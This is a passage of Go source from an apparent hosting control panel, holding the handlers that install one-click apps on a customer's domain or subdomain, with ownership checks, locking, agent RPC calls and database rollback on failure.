//  1. Domain + slug validation.
//  2. Input validation against the manifest schema.
//  3. Tenant CREATE on the agent (idempotent; "already exists" is tolerated).
//  4. Database provisioning on the agent (when the manifest requires one).
//  5. Agent InstallApp RPC.
//  6. Panel-side installed_apps row creation.
//  7. Manifest cron entries provisioned as panel cron jobs (best-effort).
func (h *Handler) InstallApp(w http.ResponseWriter, r *http.Request) {
	if h.applyPusher == nil {
		httputil.RespondError(w, http.StatusServiceUnavailable, "agent_dialer_not_configured")
		return
	}

	accountID := mw.AccountIDFromCtx(r.Context())
	domainID, err := uuid.Parse(chi.URLParam(r, "domainID"))
	if err != nil {
		httputil.RespondError(w, http.StatusBadRequest, "invalid_domain_id")
		return
	}
	slug := chi.URLParam(r, "slug")

	// Verify the domain exists and belongs to this account.
	domain, err := h.domains.FindByID(r.Context(), domainID)
	if err != nil || domain == nil || domain.AccountID != accountID || domain.Status == models.DomainStatusDeleted {
		httputil.RespondError(w, http.StatusNotFound, "domain_not_found")
		return
	}

	// Decode request body.
	var req installAppRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		httputil.RespondError(w, http.StatusBadRequest, "invalid_request_body")
		return
	}

	// Normalise and validate the install path.
	installPath, err := normalizeInstallPath(req.Path)
	if err != nil {
		httputil.RespondError(w, http.StatusBadRequest, "invalid_path")
		return
	}

	// Domain-only dedup check against the databases table (WordPress installs
	// record their path here). A generic install onto that path would corrupt
	// the existing site. Subdomain installs have distinct docroots so they
	// skip this check.
	existingDBs, _ := h.databases.ListByDomain(r.Context(), domainID)
	for _, d := range existingDBs {
		if d.InstallPath == installPath {
			httputil.RespondError(w, http.StatusConflict, "install_already_exists_at_path")
			return
		}
	}

	// Resolve the account and verify it is placed on a node.
	account, err := h.accounts.FindByID(r.Context(), accountID)
	if err != nil || account == nil {
		httputil.RespondError(w, http.StatusNotFound, "account_not_found")
		return
	}

	// Compute docroot and site URL using the same logic as InstallWordPress.
	scheme := "http"
	if domain.SSLEnabled && h.probeAccountHTTPS(r.Context(), account, domain.Name) {
		scheme = "https"
	}
	docRoot := wordpressDocumentRoot(domain, installPath)
	siteURL := scheme + "://" + domain.Name + installPath

	t := installTarget{
		DomainID:     domainID,
		SubdomainID:  nil,
		SiteDomain:   domain.Name,
		DocumentRoot: docRoot,
		SiteURL:      siteURL,
		InstallPath:  installPath,
	}

	var choice dbChoice
	if req.Database != nil {
		choice = *req.Database
	}
	h.runAppInstall(w, r, accountID, account, t, slug, req.Inputs, req.SizingLevel, choice)
}

// InstallAppOnSubdomain is the generic one-click installer scoped to a subdomain.
// The app is installed at the subdomain's document root, served at <prefix>.<parent>.
func (h *Handler) InstallAppOnSubdomain(w http.ResponseWriter, r *http.Request) {
	if h.applyPusher == nil {
		httputil.RespondError(w, http.StatusServiceUnavailable, "agent_dialer_not_configured")
		return
	}

	accountID := mw.AccountIDFromCtx(r.Context())
	subID, err := uuid.Parse(chi.URLParam(r, "subdomainID"))
	if err != nil {
		httputil.RespondError(w, http.StatusBadRequest, "invalid_subdomain_id")
		return
	}
	slug := chi.URLParam(r, "slug")

	// Resolve the subdomain and verify ownership.
	sub, err := h.subdomains.FindByID(r.Context(), subID)
	if err != nil || sub == nil || sub.AccountID != accountID || sub.Status == models.DomainStatusDeleted {
		httputil.RespondError(w, http.StatusNotFound, "subdomain_not_found")
		return
	}

	// Resolve the parent domain (needed for the FQDN and tenant CREATE RPC).
	// The parent must belong to the caller too: a subdomain row is only as
	// trustworthy as the domain it hangs off.
	parent, ok := h.accountDomainByID(w, r, sub.DomainID)
	if !ok {
		return
	}

	// Decode request body.
	var req installSubdomainAppRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		httputil.RespondError(w, http.StatusBadRequest, "invalid_request_body")
		return
	}

	// Resolve the account.
	account, err := h.accounts.FindByID(r.Context(), accountID)
	if err != nil || account == nil {
		httputil.RespondError(w, http.StatusNotFound, "account_not_found")
		return
	}

	// Build the FQDN and scheme. Use the parent domain's SSLEnabled flag —
	// the subdomain is served under the same vhost / cert as the parent.
	fqdn := sub.Prefix + "." + parent.Name
	scheme := "http"
	if parent.SSLEnabled && h.probeAccountHTTPS(r.Context(), account, fqdn) {
		scheme = "https"
	}

	t := installTarget{
		DomainID:     sub.DomainID,
		SubdomainID:  &sub.ID,
		SiteDomain:   fqdn,
		DocumentRoot: sub.DocumentRoot,
		SiteURL:      scheme + "://" + fqdn,
		InstallPath:  "", // always the subdomain root
	}

	var choice dbChoice
	if req.Database != nil {
		choice = *req.Database
	}
	h.runAppInstall(w, r, accountID, account, t, slug, req.Inputs, req.SizingLevel, choice)
}

// respondInstallTargetError answers an install refused because of its
// target; any other error is a failed lookup.
func respondInstallTargetError(w http.ResponseWriter, err error) {
	if errors.Is(err, service.ErrStaticSiteEnabled) {
		httputil.RespondError(w, http.StatusConflict, "static_site_enabled")
		return
	}
	httputil.RespondError(w, http.StatusInternalServerError, "install_target_lookup_failed")
}

// startInstall stores row as installing, asks the node to install, and
// stores the job id; it writes the error response and returns false on
// failure. At the domain itself the row goes in under the account lock
// after RefuseStaticSite, the lock turning static hosting on takes to look
// for installs, so one of the two always sees the other; the lock is let
// go before the node is asked. A subdomain install needs no lock.
func (h *Handler) startInstall(w http.ResponseWriter, r *http.Request, client *agentclient.Client,
	req *agentv1.InstallAppRequest, row *models.InstalledApp, t installTarget, dbOwned bool,
) bool {
	ctx := r.Context()
	var err error
	if t.SubdomainID == nil {
		err = h.limits.WithAccountLock(ctx, row.AccountID, func(tx *sql.Tx, _ *models.Account) error {
			if err := service.RefuseStaticSite(ctx, tx, t.DomainID); err != nil {
				return err
			}
			return repo.NewInstalledAppRepo(tx).Create(ctx, row)
		})
	} else {
		err = h.installedApps.Create(ctx, row)
	}
	if err != nil {
		slog.Error("app install: record create failed", "account_id", row.AccountID, "site_domain", t.SiteDomain, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
		h.dropInstallDatabase(context.WithoutCancel(ctx), row, dbOwned)
		if respondLimitError(w, err) {
			return false
		}
		status, code := installRowError(err)
		httputil.RespondError(w, status, code)
		return false
	}

	// The node may start the install as soon as it has the request, so
	// neither the call nor storing its job id may stop with the client.
	nodeCtx := context.WithoutCancel(ctx)
	installCtx, cancelInstall := context.WithTimeout(nodeCtx, installCallTimeout)
	defer cancelInstall()
	resp, err := client.InstallApp(installCtx, req)
	if err != nil {
		slog.Error("app install: agent rpc failed", "account_id", row.AccountID, "site_domain", t.SiteDomain, "slug", row.AppSlug, "error", err) // #nosec G706 -- slog JSON handler escapes structured values
		if installMayHaveStarted(err) {
			// The row stays installing without a job id, with its
			// database, like an install in progress: it ends as unconfirmed
			// after InstallStartTimeout and is cleaned up by uninstall.
			return true
		}
		// The node refused: free the path for a new try, and drop what
		// was made for this install so it blocks nothing either. A row
		// whose delete fails ends as unconfirmed after InstallStartTimeout and
		// is uninstalled like any other.
		if err := h.installedApps.Delete(nodeCtx, row.ID); err != nil {
			slog.Warn("app install: remove refused install row", "install_id", row.ID, "error", err)
		}
		h.dropInstallDatabase(nodeCtx, row, dbOwned)
		httputil.RespondError(w, http.StatusBadGateway, "install_failed")
		return false
	}
	row.AgentJobID = resp.GetJobId()
	storeCtx, cancelStore := context.WithTimeout(nodeCtx, 10*time.Second)
	defer cancelStore()
	if err := h.installedApps.SetJobID(storeCtx, row.ID, row.AgentJobID); err != nil {
		// The install runs on the node, but the panel cannot follow it;
		// the row ends as unconfirmed after InstallStartTimeout, once the
		// node's own limit on the install has passed.
		slog.Error("app install: store job id failed", "install_id", row.ID, "job_id", row.AgentJobID, "error", err)
		httputil.RespondError(w, http.StatusInternalServerError, "install_record_failed")
		return false
	}
	return true
}

// dropInstallDatabase drops the database an install made for itself when
// the install did not start. Best effort: failures are logged.
func (h *Handler) dropInstallDatabase(ctx context.Context, row *models.InstalledApp, dbOwned bool) {
	if !dbOwned || row.DatabaseID == nil {
		return
	}
	account, err := h.accounts.FindByID(ctx, row.AccountID)
	if err != nil || account == nil || account.NodeID == nil {
		slog.Warn("app install: drop install database: account lookup failed", "account_id", row.AccountID, "error", err)
		return
	}
	h.rollbackInstallDatabase(ctx, row.AccountID, *account.NodeID, *row.DatabaseID, row.ID)
}

func (h *Handler) rollbackInstallDatabase(ctx context.Context, accountID, nodeID, dbID, installID uuid.UUID) {
	if err := h.releaseInstallDatabase(ctx, accountID, nodeID, dbID, installID); err != nil {
		slog.Warn("app install: database rollback not confirmed", "db_id", dbID, "error", err)
	}
}

// releaseInstallDatabase removes only the reservation made for this install.
// A failed CREATE can mean the name belonged to another database, or that
// provisioning failed after the node had already saved our database.
func (h *Handler) releaseInstallDatabase(ctx context.Context, accountID, nodeID, dbID, installID uuid.UUID) error {
	ctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), installRollbackLimit)
	defer cancel()
	// Resolve the node before locking. No second pooled connection is
	// needed while another request may be waiting for this database.
	client, err := h.applyPusher.ProvisioningClient(ctx, nodeID)
	if err != nil {
		return fmt.Errorf("dial for database rollback: %w", err)
	}
	defer func() {
		if err := client.Close(); err != nil {
			slog.Warn("app install: close rollback client", "error", err)
		}
	}()
	return h.limits.WithAccountLock(ctx, accountID, func(tx *sql.Tx, account *models.Account) error {
		if account.NodeID == nil || *account.NodeID != nodeID {
			return errors.New("account moved during install")
		}
		// FOR UPDATE also excludes new foreign key references from apps
		// using this database, including installs on subdomains.
		var name, engine, user string
		err := tx.QueryRowContext(ctx, `SELECT name, engine, username FROM databases
			WHERE id=$1 AND account_id=$2 AND domain_id IS NOT NULL FOR UPDATE`, dbID, accountID).Scan(&name, &engine, &user)
		if errors.Is(err, sql.ErrNoRows) {
			return nil
		}
		if err != nil {
			return fmt.Errorf("lock install database: %w", err)
		}
		var shared bool
		if err := tx.QueryRowContext(ctx, `SELECT EXISTS (
			SELECT 1 FROM installed_apps WHERE database_id=$1 AND id<>$2)`, dbID, installID).Scan(&shared); err != nil {
			return fmt.Errorf("check install database use: %w", err)
		}
		if shared {
			// The customer reused the database. Release the failed install's
			// path and ownership so a retry or domain removal leaves it alone.
			if _, err := tx.ExecContext(ctx, `UPDATE databases SET domain_id=NULL, install_path='' WHERE id=$1`, dbID); err != nil {
				return fmt.Errorf("release database path: %w", err)
			}
			if _, err := tx.ExecContext(ctx, `UPDATE installed_apps SET database_id=NULL, database_owned=false
				WHERE id=$1 AND database_id=$2`, installID, dbID); err != nil {
				return fmt.Errorf("release database ownership: %w", err)
			}
			return nil
		}
		nodeCtx, cancelNode := context.WithTimeout(ctx, databaseDropLimit)
		defer cancelNode()
		tenant := accountID.String()
		db, err := installDatabaseOnNode(nodeCtx, client, tenant, name)
		switch {
		case err != nil:
			return err
		case db == nil:
			// A prior attempt already removed the database.
		case db.GetUsername() != user || normalizeDBEngine(db.GetEngine()) != normalizeDBEngine(engine):
			slog.Warn("app install: keeping a different database on the node", "db_id", dbID)
		default:
			// The random owner was generated independently of the name.
			result, err := client.ApplyChange(nodeCtx, &agentv1.ChangeRequest{
				OperationId: uuid.NewString(), TenantId: tenant, Type: agentv1.ChangeType_DELETE,
				Change: &agentv1.ChangeRequest_Database{Database: &agentv1.Database{Name: name, Engine: engine, Username: user}},
			})
			if err != nil || !result.GetSuccess() {
				// The node may have applied the delete but lost its reply.
				verifyCtx, cancelVerify := context.WithTimeout(ctx, 10*time.Second)
				defer cancelVerify()
				remaining, verifyErr := installDatabaseOnNode(verifyCtx, client, tenant, name)
				if verifyErr != nil || remaining != nil {
					return errors.Join(errors.New("node did not confirm database removal"), err, verifyErr)
				}
			}
		}
		return repo.NewDatabaseRepo(tx).Delete(ctx, dbID)
	})
}

func installDatabaseOnNode(ctx context.Context, client *agentclient.Client, tenant, name string) (*agentv1.Database, error) {
	res, err := client.GetResource(ctx, tenant, "database", name)
	if status.Code(err) == codes.NotFound {
		// NotFound also covers a missing tenant.
		found, err := client.GetResource(ctx, tenant, "tenant", tenant)
		if err != nil || found.GetTenant().GetId() != tenant {
			return nil, errors.Join(errors.New("cannot confirm database absence"), err)
		}
		return nil, nil
	}
	if err != nil {
		return nil, fmt.Errorf("verify install database: %w", err)
	}
	db := res.GetDatabase()
	if db.GetName() != name || db.GetUsername() == "" || db.GetEngine() == "" {
		return nil, errors.New("incomplete database identity from node")
	}
	return db, nil
}

// installRowError answers a failed install row: refused by static hosting,
// taken by a concurrent install at the same path, or a panel failure.
func installRowError(err error) (int, string) {
	switch {
	case errors.Is(err, service.ErrStaticSiteEnabled):
		return http.StatusConflict, "static_site_enabled"
	case isUniqueViolation(err):
		return http.StatusConflict, "install_already_exists_at_path"
	default:
		return http.StatusInternalServerError, "install_record_failed"
	}
}

// installCallTimeout limits the node's InstallApp call, which only starts
// the install and returns its job id.
var installCallTimeout = 30 * time.Second

// installMayHaveStarted reports whether the node may have started the
// install despite err from InstallApp. Only an answer in which the node
// itself said no proves that it did not: those codes come from its
// handler before it starts anything. Any other error can come after the
// node took the request: a limit or a client that went away (Canceled,
// DeadlineExceeded), a connection lost after sending (Unavailable, also
// used when nothing was sent, which the client cannot tell apart),
// Internal or Unknown from the transport or an unexplained failure, or an
// answer too large to read (ResourceExhausted).
func installMayHaveStarted(err error) bool {
	switch status.Code(err) {
	case codes.InvalidArgument, codes.FailedPrecondition, codes.NotFound, codes.AlreadyExists,
		codes.PermissionDenied, codes.Unauthenticated, codes.Unimplemented, codes.OutOfRange, codes.Aborted:
		return false
	default:
		return true
	}
}
